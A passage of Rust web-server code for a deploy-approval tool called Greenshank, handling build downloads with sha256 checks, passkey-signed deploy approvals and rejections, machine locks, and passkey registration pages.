        "<p class=\"mb-12\"><a class=\"house-btn house-btn-primary\" href=\"/b/{}/zip\" download>Download all as .zip</a> <span class=\"muted fs-13\">{}, unzips to one folder laid out as below</span></p>",
        b.id,
        esc(&size_text(total))
    )
}

/// One download at a time, each at most FILE_MAX in memory: a build host can't make the server
/// run out of memory with a file that unpacks to gigabytes.
static ONE_DOWNLOAD: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// The whole release as one .zip, for a Windows program and its files: unzipped, it
/// is laid out as built, under a folder named for the project and release.
async fn build_zip(State(w): State<Web>, UrlPath(id): UrlPath<i64>) -> Response {
    let store = w.app.artifacts.clone();
    // The build's row under the database lock; the unpacking without it, so the rest of the
    // server (approvals, the build host's posts) doesn't wait on a large download.
    let got = match w.app.blocking(move |c| Ok(db::builds(c, Some(id), 1)?.into_iter().next())).await {
        Ok(Some(b)) if !b.files.is_empty() => tokio::task::spawn_blocking(move || -> anyhow::Result<Option<(String, Vec<u8>)>> {
            let top = crate::package::zip_top(&b.project, &b.release);
            let _one = ONE_DOWNLOAD.lock().unwrap_or_else(|e| e.into_inner());
            let (f, _) = crate::deploy::open_artifact(&store, b.artifact.as_deref().unwrap_or(""))?;
            let zip = crate::package::zip_from(std::io::BufReader::new(f), &b.files, &top, crate::package::FILE_MAX)?;
            Ok(Some((top, zip)))
        })
        .await
        .map_err(anyhow::Error::from)
        .and_then(|r| r),
        Ok(_) => Ok(None),
        Err(e) => Err(e),
    };
    match got {
        Ok(Some((top, data))) => (
            [
                (axum::http::header::CONTENT_TYPE, "application/zip".to_string()),
                (axum::http::header::CONTENT_DISPOSITION, format!("attachment; filename=\"{top}.zip\"")),
                (axum::http::header::X_CONTENT_TYPE_OPTIONS, "nosniff".to_string()),
            ],
            data,
        )
            .into_response(),
        Ok(None) => plain(StatusCode::NOT_FOUND, "No such build, or it has no files to download."),
        Err(e) => plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    }
}

async fn build_file(State(w): State<Web>, UrlPath((id, path)): UrlPath<(i64, String)>) -> Response {
    let store = w.app.artifacts.clone();
    let got = match w.app.blocking(move |c| Ok(db::builds(c, Some(id), 1)?.into_iter().next())).await {
        Ok(Some(b)) => tokio::task::spawn_blocking(move || -> anyhow::Result<Option<(String, Vec<u8>)>> {
            let Some(want) = b.files.iter().find(|f| f.path == path).cloned() else { return Ok(None) };
            if want.size > crate::package::FILE_MAX {
                anyhow::bail!("{path} is too big to download from this page ({} MiB at most)", crate::package::FILE_MAX >> 20);
            }
            let _one = ONE_DOWNLOAD.lock().unwrap_or_else(|e| e.into_inner());
            let (f, _) = crate::deploy::open_artifact(&store, b.artifact.as_deref().unwrap_or(""))?;
            let Some(data) = crate::package::file_from(std::io::BufReader::new(f), &path, want.size)? else { return Ok(None) };
            // What is handed out is what the page lists.
            use sha2::Digest;
            let got: String = sha2::Sha256::digest(&data).iter().map(|b| format!("{b:02x}")).collect();
            if got != want.sha256 {
                anyhow::bail!("{path} in the stored artifact doesn't match its listed sha256");
            }
            Ok(Some((path, data)))
        })
        .await
        .map_err(anyhow::Error::from)
        .and_then(|r| r),
        Ok(None) => Ok(None),
        Err(e) => Err(e),
    };
    match got {
        Ok(Some((path, data))) => {
            let name: String = path.rsplit('/').next().unwrap_or("file").chars().filter(|c| c.is_ascii_alphanumeric() || "._-".contains(*c)).collect();
            (
                [
                    (axum::http::header::CONTENT_TYPE, "application/octet-stream".to_string()),
                    (axum::http::header::CONTENT_DISPOSITION, format!("attachment; filename=\"{name}\"")),
                    (axum::http::header::X_CONTENT_TYPE_OPTIONS, "nosniff".to_string()),
                ],
                data,
            )
                .into_response()
        }
        Ok(None) => plain(StatusCode::NOT_FOUND, "No such file in that build."),
        Err(e) => plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    }
}

async fn build_log(State(w): State<Web>, UrlPath(id): UrlPath<i64>) -> Response {
    match w.app.blocking(move |c| Ok(db::builds(c, Some(id), 1)?.into_iter().next())).await {
        Ok(Some(b)) => {
            let log = b.message.unwrap_or_default();
            let now = current_step(&log, now_ms()).unwrap_or_else(|| "Waiting to start".into());
            noted(Json(json!({ "state": b.state, "log": log, "now": now })).into_response(), "")
        }
        Ok(None) => jerr(StatusCode::NOT_FOUND, "no such build"),
        Err(e) => jerr(StatusCode::INTERNAL_SERVER_ERROR, format!("{e:#}")),
    }
}

async fn deploy_state(State(w): State<Web>, UrlPath(id): UrlPath<i64>) -> Response {
    let found = w.app.blocking(move |c| Ok(db::deployments(c, Some(id), 1)?.into_iter().next())).await;
    match found {
        Ok(Some(d)) => {
            let host = w
                .app
                .blocking({
                    let e = d.env.clone();
                    move |c| Ok(db::env(c, &e)?.map(|e| capital(&e.host)))
                })
                .await
                .ok()
                .flatten()
                .unwrap_or_default();
            let words = match (d.state.as_str(), d.outcome.as_deref()) {
                ("finished", Some("deployed")) => format!("{} is running {}. Its health check passed.", host, d.release),
                ("finished", Some(o)) => format!("{} {}: {}", d.release, outcome_words(o), d.message.as_deref().unwrap_or("")),
                ("queued", _) if held(&d) => format!("{}.", capital(d.message.as_deref().unwrap_or(""))),
                ("queued" | "sending", _) => format!("Sending to {host}…"),
                ("running", _) => format!("{host} is applying it…"),
                _ => "Waiting.".into(),
            };
            noted(Json(json!({ "state": d.state, "outcome": d.outcome, "words": words })).into_response(), "")
        }
        Ok(None) => jerr(StatusCode::NOT_FOUND, "no such deploy"),
        Err(e) => jerr(StatusCode::INTERNAL_SERVER_ERROR, format!("{e:#}")),
    }
}

/// What the page posts after a passkey touch.
#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct Touch {
    credential_id: String,
    authenticator_data: String,
    client_data_json: String,
    signature: String,
}

impl Touch {
    fn assertion(&self) -> Assertion {
        Assertion { authenticator_data: self.authenticator_data.clone(), client_data_json: self.client_data_json.clone(), signature: self.signature.clone() }
    }
}

fn keys_for(c: &rusqlite::Connection, credential_id: &str) -> anyhow::Result<Vec<String>> {
    let keys: Vec<String> = db::passkeys(c)?.into_iter().filter(|k| k.credential_id == credential_id).map(|k| k.public_key).collect();
    if keys.is_empty() {
        anyhow::bail!("that passkey isn't one Greenshank knows");
    }
    Ok(keys)
}

/// Is the stored statement still exactly what the target expects next? If another deploy
/// reached the machine since the page loaded, sending this one would only be refused there.
/// How long Approve waits for the machine to say it is still where the page left it: under
/// nginx's 60 s `proxy_read_timeout`, so a slow machine gets its own words, not a 504 that the
/// sign-in proxy shows as "Sign-in unavailable". Nothing is sent when it runs out.
pub const STILL_CURRENT_WAIT: std::time::Duration = std::time::Duration::from_secs(40);

async fn still_current(w: &Web, id: i64) -> Result<(), String> {
    match tokio::time::timeout(STILL_CURRENT_WAIT, still_current_now(w, id)).await {
        Ok(r) => r,
        Err(_) => Err(format!("the machine didn't answer within {} s, so nothing was sent and nothing changed; approve again in a minute", STILL_CURRENT_WAIT.as_secs())),
    }
}

async fn still_current_now(w: &Web, id: i64) -> Result<(), String> {
    let permit = w.ssh.clone().acquire_owned().await.map_err(|e| e.to_string())?;
    let w2 = w.clone();
    // The permit goes with the blocking call: when Approve stops waiting, the ssh it started runs
    // on, and must keep counting against the limit until it ends.
    tokio::task::spawn_blocking(move || -> anyhow::Result<()> {
        let _permit = permit;
        let c = w2.app.db.lock().unwrap_or_else(|e| e.into_inner());
        let d = db::deployments(&c, Some(id), 1)?.into_iter().next().ok_or_else(|| anyhow::anyhow!("no deployment {id}"))?;
        let env = db::env(&c, &d.env)?.ok_or_else(|| anyhow::anyhow!("its env is gone"))?;
        drop(c);
        let Some(Ok(Statement::Deploy(s))) = d.statement.as_deref().map(Statement::parse) else { anyhow::bail!("reload the page: the deploy isn't prepared yet") };
        let req = deploy::Request {
            id,
            project: &env.project,
            env: &env.name,
            host: &env.host,
            app: &env.app,
            release: &d.release,
            commit: &d.commit,
            artifact: &d.artifact,
            hotfix: d.hotfix,
        };
        let (last, current) = deploy::target_view(w2.app.transport.as_ref(), &req)?;
        if s.target_seq != last + 1 || s.from != current {
            anyhow::bail!("the machine changed since this page loaded (another deploy reached it); reload the page and approve again");
        }
        Ok(())
    })
    .await
    .map_err(|e| e.to_string())?
    .map_err(|e| format!("{e:#}"))
}

async fn approve(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>, Json(t): Json<Touch>) -> Response {
    let by = format!("web:{}", who(&h));
    let origin = w.cfg.origin.clone();
    let cred = t.credential_id.clone();
    let note = |extra: &str| format!("deployment {id} with passkey {cred} {extra}");
    // 1. The passkey, first: nothing reaches a machine for a request without a valid touch.
    let assertion = t.assertion();
    let (o2, c2) = (origin.clone(), t.credential_id.clone());
    let verified = w
        .app
        .blocking(move |c| {
            let d = db::deployments(c, Some(id), 1)?.into_iter().next().ok_or_else(|| anyhow::anyhow!("no deployment {id}"))?;
            if d.state != "waiting_approval" {
                anyhow::bail!("this deploy is no longer waiting");
            }
            let statement = d.statement.clone().ok_or_else(|| anyhow::anyhow!("reload the page: the deploy isn't prepared yet"))?;
            match Statement::parse(&statement) {
                Ok(Statement::Deploy(x)) if x.not_after > now_ms() / 1000 + 30 => {}
                _ => anyhow::bail!("the approval window has closed; reload the page"),
            }
            // An early check; the target checks again against its own pinned keys.
            passkey::verify(&statement, &assertion, &o2, &keys_for(c, &c2)?).map_err(|e| anyhow::anyhow!("{}", plain_reason(&e.0)))?;
            Ok(statement)
        })
        .await;
    let statement = match verified {
        Ok(s) => s,
        Err(e) => return noted(jerr(StatusCode::BAD_REQUEST, format!("{e:#}")), note(&format!("refused: {e:#}"))),
    };
    // 2. Is it still what the machine expects next?
    if let Err(e) = still_current(&w, id).await {
        w.checked.lock().unwrap_or_else(|e| e.into_inner()).remove(&id);
        return noted(jerr(StatusCode::CONFLICT, e.clone()), note(&format!("refused: {e}")));
    }
    // 3. Record and send.
    let recorded = w
        .app
        .blocking(move |c| {
            let approval = serde_json::to_string(&json!({
                "authenticator_data": t.authenticator_data,
                "client_data_json": t.client_data_json,
                "signature": t.signature,
            }))?;
            if !db::approve(c, id, &statement, &approval, &by, now_ms())? {
                anyhow::bail!("this deploy changed while you were approving; reload the page");
            }
            let d = db::deployments(c, Some(id), 1)?.into_iter().next().ok_or_else(|| anyhow::anyhow!("no deployment {id}"))?;
            let host = db::env(c, &d.env)?.map(|e| capital(&e.host)).unwrap_or(d.env);
            Ok((host, hex(&Sha256::digest(statement.as_bytes()))))
        })
        .await;
    match recorded {
        Ok((host, sha)) => match w.app.workers.deploy(id) {
            Queued::Yes => noted(
                Json(json!({ "message": format!("Approved. Sending to {host}, which checks your passkey itself before installing…") })).into_response(),
                note(&format!("approved statement sha256 {sha}")),
            ),
            Queued::Full => {
                let _ = w
                    .app
                    .blocking(move |c| {
                        db::finish_deployment(c, id, "not_sent", "the deploy queue was full", now_ms())?;
                        db::unsupersede(c, id)
                    })
                    .await;
                jerr(StatusCode::SERVICE_UNAVAILABLE, "Greenshank is busy; ask for the deploy again later")
            }
        },
        Err(e) => noted(jerr(StatusCode::BAD_REQUEST, format!("{e:#}")), note(&format!("refused: {e:#}"))),
    }
}

async fn reject(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>, Json(t): Json<Touch>) -> Response {
    let by = format!("web:{}", who(&h));
    let origin = w.cfg.origin.clone();
    let cred = t.credential_id.clone();
    let done = w
        .app
        .blocking(move |c| {
            let d = db::deployments(c, Some(id), 1)?.into_iter().next().ok_or_else(|| anyhow::anyhow!("no deployment {id}"))?;
            passkey::verify(&reject_text(&d), &t.assertion(), &origin, &keys_for(c, &t.credential_id)?).map_err(|e| anyhow::anyhow!("{}", plain_reason(&e.0)))?;
            if !db::reject(c, id, &by, now_ms())? {
                anyhow::bail!("this deploy is no longer waiting");
            }
            Ok(d.release)
        })
        .await;
    match done {
        Ok(release) => {
            noted(Json(json!({ "message": format!("Rejected. {release} will not be installed.") })).into_response(), format!("deployment {id} rejected with passkey {cred}"))
        }
        Err(e) => noted(jerr(StatusCode::BAD_REQUEST, format!("{e:#}")), format!("deployment {id} reject refused: {e:#}")),
    }
}

/// Cancel a deploy held for a root change (docs/apply-root.md §4): the machine's refusal,
/// so no passkey, but the same-origin guard applies to it like to every other change.
async fn cancel_deploy(State(w): State<Web>, UrlPath(id): UrlPath<i64>) -> Response {
    match crate::api::cancel_watch(&w.app, id).await {
        Ok((code, body, note)) => noted((code, Json(body)).into_response(), note),
        Err(e) => jerr(StatusCode::INTERNAL_SERVER_ERROR, format!("{e:#}")),
    }
}

fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect()
}

// --- Locks -------------------------------------------------------------------------------------

/// The lock form's "For" drop-down, as the kit's house-drop (v3.4.0). `rid` is already escaped.
fn lock_period(rid: &str) -> String {
    format!(
        "<label class=\"for\" for=\"hours-{rid}\">For</label><span class=\"house-drop\"><select id=\"hours-{rid}\" class=\"hours house-select\"><option value=\"1\">1 hour</option><option value=\"6\">6 hours</option><option value=\"24\" selected>1 day</option><option value=\"72\">3 days</option><option value=\"168\">1 week</option><option value=\"720\">30 days</option></select></span>"
    )
}

async fn locks_page(State(w): State<Web>, h: HeaderMap) -> Response {
    let found = w.app.blocking(|c| Ok((db::envs(c)?, db::passkeys(c)?, db::waiting_count(c)?))).await;
    let (envs, keys, wait) = match found {
        Ok(x) => x,
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    let mut body = String::from("<main><div class=\"house-head\"><div><h1 class=\"house-title\">Locks</h1><p class=\"house-sub\">As each machine reports them now</p></div></div>");
    body.push_str("<p class=\"intro house-sub\">A lock stops every deploy to a machine until it ends or you unlock it; only a hotfix you approve goes through. Locking and unlocking from here needs your passkey. For a stop that must hold whatever happens, freeze the machine by hand instead (runbook: \"Freeze a target\").</p><div class=\"stack\">");
    if envs.is_empty() {
        body.push_str("<p class=\"empty-note\">No machines yet.</p>");
    }
    let creds: Vec<String> = keys.iter().map(|k| k.credential_id.clone()).collect();
    for env in &envs {
        let host = capital(&env.host);
        // One machine at a time, few at once: this page asks each machine directly.
        let view = {
            let _permit = w.ssh.clone().acquire_owned().await;
            let (t, hst, e) = (w.app.transport.clone(), env.host.clone(), env.name.clone());
            tokio::task::spawn_blocking(move || deploy::lock_view(t.as_ref(), &hst, &e)).await.map_err(anyhow::Error::from).and_then(|r| r)
        };
        let shown_seq = view.as_ref().ok().and_then(|v| v.locked.as_ref().map(|l| l.0)).map(|n| n.to_string()).unwrap_or_default();
        let _ = write!(
            body,
            "<section class=\"panel lockbox\" data-env=\"{}\" data-lock-seq=\"{shown_seq}\" data-rpid=\"{}\" data-creds=\"{}\"><div class=\"panel-head\"><h2>{} <span class=\"muted\">{} · {}</span></h2></div><div class=\"panel-body\">",
            esc(&env.name),
            esc(&w.rp_id),
            esc(&creds.join(",")),
            esc(&host),
            esc(&env.project),
            esc(&env.name)
        );
        match view {
            Err(e) => {
                let _ = write!(
                    body,
                    "<div class=\"warn-box\">Greenshank can't reach {} right now, so its locks can't be shown or changed from here.<details class=\"mt-6\"><summary>What went wrong</summary><pre class=\"log\">{}</pre></details></div>",
                    esc(&host),
                    esc(&format!("{e:#}"))
                );
            }
            Ok(v) => {
                let state = match (&v.locked, v.frozen) {
                    (_, true) => status("bad", "lock", "Frozen by hand"),
                    (Some((seq, reason, until)), _) => format!(
                        "{} <span class=\"muted\">lock {seq}: {}{}</span>",
                        status("warn", "lock", "Locked"),
                        esc(reason),
                        until.map(|u| format!(", until {}", time(u.saturating_mul(1000).min(i64::MAX as u64) as i64))).unwrap_or_else(|| ", until you unlock it".into())
                    ),
                    (None, false) => status("good", "good", "Not locked: deploys can go ahead"),
                };
                let _ = write!(body, "<div class=\"locks\">{state}</div>");
                if !v.gated {
                    let _ = write!(
                        body,
                        "<p class=\"muted fs-13 mt-6\">{} isn't gated, so it takes locks without checking a passkey; Greenshank still asks for yours here.</p>",
                        esc(&host)
                    );
                }
                if keys.is_empty() {
                    body.push_str("<p class=\"muted mt-10\"><a href=\"/passkeys\">Register a passkey</a> to lock or unlock from here.</p>");
                } else if v.frozen {
                    // The machine says only that it is frozen: by this env's file, or by `all`, which
                    // freezes every env on it. Both lines, each saying what it lifts.
                    body.push_str("<p class=\"muted mt-10\">A freeze can only be lifted on the machine itself, by removing its file. An env stays frozen while either its own file or all is there, so if the list shows both, remove both. See which is there:</p>");
                    body.push_str("<code class=\"run-line\">ls /services/greenshank-receive/freeze/</code>");
                    let _ = write!(
                        body,
                        "<p class=\"muted mt-10\">If it lists {0}, this removes {0}'s own freeze:</p><code class=\"run-line\">sudo rm /services/greenshank-receive/freeze/{0}</code>",
                        esc(&env.name)
                    );
                    body.push_str("<p class=\"muted mt-10\">If it lists all, this removes the freeze on the whole machine (an env with its own file stays frozen):</p><code class=\"run-line\">sudo rm /services/greenshank-receive/freeze/all</code>");
                } else {
                    body.push_str("<div class=\"form-row lock-form\">");
                    if v.locked.is_some() {
                        let _ = write!(body, "<button class=\"house-btn prepare\" data-action=\"unlock\">Prepare unlock<span class=\"sr\"> for {}</span></button>", esc(&env.name));
                    }
                    if v.locked.is_some() {
                        body.push_str("<p class=\"muted basis-full fs-13\">Locking again never shortens the lock in place: its end stays if it is later, and its reason is kept alongside yours. To end it sooner, unlock first.</p>");
                    }
                    let _ = write!(
                        body,
                        "<label class=\"form-label basis-full\" for=\"reason-{rid}\">Lock for a reason (letters A–Z, digits and punctuation), for example a clean-run period</label><input id=\"reason-{rid}\" class=\"reason\" maxlength=\"200\">{period}<button class=\"house-btn prepare\" data-action=\"lock\">Prepare lock<span class=\"sr\"> for {rid}</span></button></div>",
                        rid = esc(&env.name),
                        period = lock_period(&esc(&env.name))
                    );
                    body.push_str("<div class=\"sign\" hidden><pre class=\"log stmt-text\"></pre><button class=\"house-btn house-btn-primary sign-btn\"><svg class=\"i\" aria-hidden=\"true\"><use href=\"#i-token\"/></svg><span>Sign with passkey</span></button></div><div class=\"lock-out mt-10\" aria-live=\"polite\" tabindex=\"-1\"></div>");
                }
            }
        }
        body.push_str("</div></section>");
    }
    body.push_str("</div></main>");
    page(mesh_nav(&w).await, "Locks", "locks", wait as usize, &who(&h), &body).into_response()
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct LockRequest {
    env: String,
    /// "lock" or "unlock".
    action: String,
    #[serde(default)]
    reason: String,
    #[serde(default)]
    hours: u64,
    /// For an unlock: the lock number the page showed.
    #[serde(default)]
    lock_seq: Option<u64>,
}

/// Step one: ask the machine and build the exact statement to sign.
async fn prepare_lock(State(w): State<Web>, Json(r): Json<LockRequest>) -> Response {
    if r.action == "lock" && r.reason.chars().any(|c| !(' '..='~').contains(&c)) {
        return jerr(StatusCode::BAD_REQUEST, "the reason can use only letters A–Z, digits and punctuation");
    }
    let reason: String = r.reason.chars().take(200).collect::<String>().trim().to_string();
    let command: &'static str = match r.action.as_str() {
        "lock" if reason.is_empty() => return jerr(StatusCode::BAD_REQUEST, "say why: a lock needs a reason"),
        "lock" if !(1..=720).contains(&r.hours) => return jerr(StatusCode::BAD_REQUEST, "a lock lasts from 1 hour to 30 days"),
        "lock" => "lock",
        "unlock" => "unlock",
        _ => return jerr(StatusCode::BAD_REQUEST, "unknown action"),
    };
    let env = match w
        .app
        .blocking({
            let e = r.env.clone();
            move |c| db::env(c, &e)
        })
        .await
    {
        Ok(Some(e)) => e,
        _ => return jerr(StatusCode::NOT_FOUND, "no such machine"),
    };
    let _permit = w.ssh.clone().acquire_owned().await;
    let until = (now_ms() / 1000).saturating_add(r.hours.min(720).saturating_mul(3600));
    let (t, host, name, reason2, shown) = (w.app.transport.clone(), env.host.clone(), env.name.clone(), reason.clone(), r.lock_seq);
    let made = tokio::task::spawn_blocking(move || -> anyhow::Result<(String, Option<deploy::LockView>)> {
        match command {
            "lock" => deploy::prepare_lock(t.as_ref(), &host, &name, &reason2, until).map(|(s, v)| (s, Some(v))),
            _ => deploy::prepare_unlock(t.as_ref(), &host, &name, shown).map(|s| (s, None)),
        }
    })
    .await
    .map_err(anyhow::Error::from)
    .and_then(|r| r);
    let (statement, view) = match made {
        Ok(x) => x,
        Err(e) => return jerr(StatusCode::BAD_REQUEST, format!("{e:#}")),
    };
    // In plain words, what signing will do, before the approver signs it.
    let hm = |t: u64| gshank_core::time::rfc3339(t.saturating_mul(1000)).replace('T', " ").replace('Z', " UTC");
    let summary = match (command, view.and_then(|v| v.locked)) {
        ("unlock", _) => format!("Unlock {} on {}. Deploys can go ahead again (unless another lock of yours comes back into force).", env.name, capital(&env.host)),
        (_, Some((_, old_reason, old_until))) if old_until.is_none_or(|u| u >= until) => format!(
            "Lock {} on {}. A stronger lock is already in place ({}), so its end stays: {}. Your reason is added to it.",
            env.name,
            capital(&env.host),
            old_reason,
            old_until.map(hm).unwrap_or_else(|| "until you unlock it".into())
        ),
        _ => format!("Lock {} on {} until {}: {}.", env.name, capital(&env.host), hm(until), reason),
    };
    let mut rnd = [0u8; 12];
    if std::fs::File::open("/dev/urandom").and_then(|mut f| std::io::Read::read_exact(&mut f, &mut rnd)).is_err() {
        return jerr(StatusCode::INTERNAL_SERVER_ERROR, "no randomness");
    }
    let pid = hex(&rnd);
    {
        // An unsigned entry is worthless, so the oldest are dropped rather than refusing.
        let mut p = w.pending.lock().unwrap_or_else(|e| e.into_inner());
        p.retain(|_, v| v.made.elapsed() < PENDING_TTL);
        while p.len() >= 16 {
            let Some(oldest) = p.iter().min_by_key(|(_, v)| v.made).map(|(k, _)| k.clone()) else { break };
            p.remove(&oldest);
        }
        p.insert(pid.clone(), PendingLock { env: env.name.clone(), host: env.host.clone(), command, statement: statement.clone(), made: Instant::now() });
    }
    noted(
        Json(json!({ "id": pid, "challenge": passkey::challenge_for(&statement), "statement": statement, "summary": summary })).into_response(),
        format!("{command} prepared for {} (pending {pid}): {}", env.name, statement.replace('\n', " | ")),
    )
}

/// Step two: the approver's passkey signed it; check, send, and report the machine's answer.
async fn apply_lock(State(w): State<Web>, UrlPath(pid): UrlPath<String>, Json(t): Json<Touch>) -> Response {
    // Taken out first, so two quick taps can't both send it; put back if the touch is wrong.
    let p = w.pending.lock().unwrap_or_else(|e| e.into_inner()).remove(&pid);
    let Some(p) = p.filter(|p| p.made.elapsed() < PENDING_TTL) else {
        return jerr(StatusCode::BAD_REQUEST, "this was already used, or prepared more than 10 minutes ago; prepare it again");
    };
    let (origin, stmt, cred) = (w.cfg.origin.clone(), p.statement.clone(), t.credential_id.clone());
    let assertion = t.assertion();
    let checked = w.app.blocking(move |c| passkey::verify(&stmt, &assertion, &origin, &keys_for(c, &cred)?).map_err(|e| anyhow::anyhow!("{}", plain_reason(&e.0)))).await;
    if let Err(e) = checked {
        w.pending.lock().unwrap_or_else(|e| e.into_inner()).insert(pid.clone(), p.clone());
        return noted(jerr(StatusCode::BAD_REQUEST, format!("{e:#}")), format!("{} of {} (pending {pid}) refused: {e:#}", p.command, p.env));
    }
    let approval = json!({ "authenticator_data": t.authenticator_data, "client_data_json": t.client_data_json, "signature": t.signature });
    let _permit = w.ssh.clone().acquire_owned().await;
    let (tr, host, command, statement) = (w.app.transport.clone(), p.host.clone(), p.command, p.statement.clone());
    let sent = tokio::task::spawn_blocking(move || deploy::send_signed(tr.as_ref(), &host, command, &statement, &approval)).await.map_err(anyhow::Error::from).and_then(|r| r);
    let stmt = p.statement.replace('\n', " | ");
    match sent {
        Ok((outcome, message)) if outcome == "locked" || outcome == "unlocked" => noted(
            Json(json!({ "message": format!("Done. {}", message.trim_end_matches('.')) + "." })).into_response(),
            format!("{} of {} with passkey {}: {outcome}: {message} Statement: {stmt}", p.command, p.env, t.credential_id),
        ),
        Ok((outcome, message)) => noted(
            jerr(StatusCode::BAD_REQUEST, format!("{} refused it: {message}", capital(&p.host))),
            format!("{} of {} refused by the machine ({outcome}): {message} Statement: {stmt}", p.command, p.env),
        ),
        Err(e) => noted(
            jerr(StatusCode::BAD_GATEWAY, format!("it may or may not have reached {}; reload this page to see its state ({e:#})", capital(&p.host))),
            format!("{} of {}: send failed after signing. Statement: {stmt}", p.command, p.env),
        ),
    }
}

// --- Passkeys ---------------------------------------------------------------------------------

/// A fresh registration challenge: the hash of a random text, kept for REGISTRATION_TTL.
fn new_registration(w: &Web) -> Option<(String, String)> {
    let mut rnd = [0u8; 32];
    std::fs::File::open("/dev/urandom").and_then(|mut f| std::io::Read::read_exact(&mut f, &mut rnd)).ok()?;
    let text = format!("greenshank-register/1\nnonce={}\n", hex(&rnd));
    let challenge = passkey::challenge_for(&text);
    let mut r = w.registrations.lock().unwrap_or_else(|e| e.into_inner());
    r.retain(|_, (_, at)| at.elapsed() < REGISTRATION_TTL);
    while r.len() >= MAX_REGISTRATIONS {
        let oldest = r.iter().min_by_key(|(_, (_, at))| *at).map(|(k, _)| k.clone());
        match oldest {
            Some(k) => r.remove(&k),
            None => break,
        };
    }
    r.insert(challenge.clone(), (text.clone(), Instant::now()));
    Some((challenge, text))
}

/// The Passkeys page renews its challenge in the background, so the clock starts near the
/// Create tap rather than at page load; the prompt still follows the tap at once (iPhone Safari).
async fn passkeys_challenge(State(w): State<Web>) -> Response {
    match new_registration(&w) {
        Some((challenge, text)) => Json(json!({ "challenge": challenge, "text": text })).into_response(),
        None => jerr(StatusCode::INTERNAL_SERVER_ERROR, "no randomness"),
    }
}

async fn passkeys_page(State(w): State<Web>, h: HeaderMap) -> Response {
    let found = w.app.blocking(|c| Ok((db::passkeys(c)?, db::waiting_count(c)?))).await;
    let (keys, wait) = match found {
        Ok(x) => x,
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    let Some((challenge, text)) = new_registration(&w) else {
        return plain(StatusCode::INTERNAL_SERVER_ERROR, "No randomness.");
    };
    // One remove nonce for this page load; each key's Remove signs it with that key's own text.
    let mut rm = [0u8; 16];
    if std::fs::File::open("/dev/urandom").and_then(|mut f| std::io::Read::read_exact(&mut f, &mut rm)).is_err() {
        return plain(StatusCode::INTERNAL_SERVER_ERROR, "No randomness.");
    }
    let nonce = hex(&rm);
    {
        let mut r = w.removals.lock().unwrap_or_else(|e| e.into_inner());
        r.retain(|_, at| at.elapsed() < REGISTRATION_TTL);
        while r.len() >= MAX_REGISTRATIONS {
            let oldest = r.iter().min_by_key(|(_, at)| **at).map(|(k, _)| k.clone());
            match oldest {
                Some(k) => r.remove(&k),
                None => break,
            };
        }
        r.insert(nonce.clone(), Instant::now());
    }
    let all_creds = keys.iter().map(|k| k.credential_id.clone()).collect::<Vec<_>>().join(",");
    let mut body = String::from("<main><div class=\"house-head\"><div><h1 class=\"house-title\">Passkeys</h1><p class=\"house-sub\">The keys that can approve</p></div></div>");
    body.push_str("<p class=\"intro house-sub\">Each gated machine checks your passkey itself, against its own list. A new key joins those lists only when you approve it with a passkey you already have, and each machine counts it 24 hours later; your monitoring tells you when it is added. A key on this page alone approves nothing.</p><div class=\"stack\">");
    body.push_str("<section class=\"panel\" aria-labelledby=\"keys-h\"><div class=\"panel-head\"><h2 id=\"keys-h\">Registered here</h2></div>");
    if keys.is_empty() {
        body.push_str("<p class=\"empty-note\">No passkeys yet.</p>");
    } else {
        body.push_str("<ul class=\"rows\" role=\"list\">");
        for k in &keys {
            // The last key can't be removed: without one, nothing could approve or add another.
            let remove = if keys.len() > 1 {
                format!(
                    "<div class=\"rm\" data-url=\"/passkeys/{}/remove?nonce={nonce}\" data-rm-challenge=\"{}\" data-rpid=\"{}\" data-creds=\"{}\" data-cred=\"{}\"><button class=\"linkbtn rm-ask\" aria-expanded=\"false\" aria-controls=\"rm-{id}\">Remove<span class=\"sr\"> {name}</span></button>\
                     <div class=\"rm-confirm\" id=\"rm-{id}\" hidden><p>Remove <strong>{name}</strong>? It stops approving through Greenshank at once. Each gated machine keeps its own copy until you drop it there.</p><div class=\"row\"><button class=\"house-btn danger-text rm-yes\">Remove with a passkey</button><button class=\"house-btn rm-no\">Cancel</button></div></div><div class=\"rm-out\" aria-live=\"polite\" tabindex=\"-1\"></div></div>",
                    k.id,
                    passkey::challenge_for(&remove_key_text(&w.cfg.origin, &k.public_key, &nonce)),
                    esc(&w.rp_id),
                    esc(&all_creds),
                    esc(&k.credential_id),
                    id = k.id,
                    name = esc(&k.name),
                )
            } else {
                String::new()
            };
            let _ = write!(
                body,
                "<li class=\"gs-row\"><span>{}</span><span class=\"what\">{} <span class=\"muted\">fingerprint {}</span></span><span class=\"gs-when\">{}</span>{remove}</li>",
                status("good", "good", "Registered"),
                esc(&k.name),
                mono(&webauthn_reg::fingerprint(&k.public_key)),
                time(k.created_ms)
            );
        }
        body.push_str("</ul>");
    }
    body.push_str("</section>");
    if !keys.is_empty() {
        // Sign a statement that approves nothing, and show exactly what happened.
        let _ = write!(
            body,
            "<section class=\"panel\" id=\"testKey\" aria-labelledby=\"test-h\" data-test-challenge=\"{}\" data-rpid=\"{}\" data-creds=\"{}\" data-test-url=\"/passkeys/test?nonce={nonce}\">\
             <div class=\"panel-head\"><h2 id=\"test-h\">Test a passkey</h2></div><div class=\"panel-body\"><p class=\"muted\">Sign with any of your passkeys to see whether it works here. It approves nothing, and nothing changes.</p>\
             <button class=\"house-btn\" id=\"testKeyBtn\">Test a passkey</button><div class=\"mt-12\" id=\"testKeyOut\" aria-live=\"polite\" tabindex=\"-1\"></div></div></section>",
            passkey::challenge_for(&test_key_text(&w.cfg.origin, &nonce)),
            esc(&w.rp_id),
            esc(&all_creds),
        );
    }
    let mut uid = [0u8; 16];
    let _ = std::fs::File::open("/dev/urandom").and_then(|mut f| std::io::Read::read_exact(&mut f, &mut uid));
    let first = keys.is_empty();
    let (code_field, create_hidden) = if first {
        (
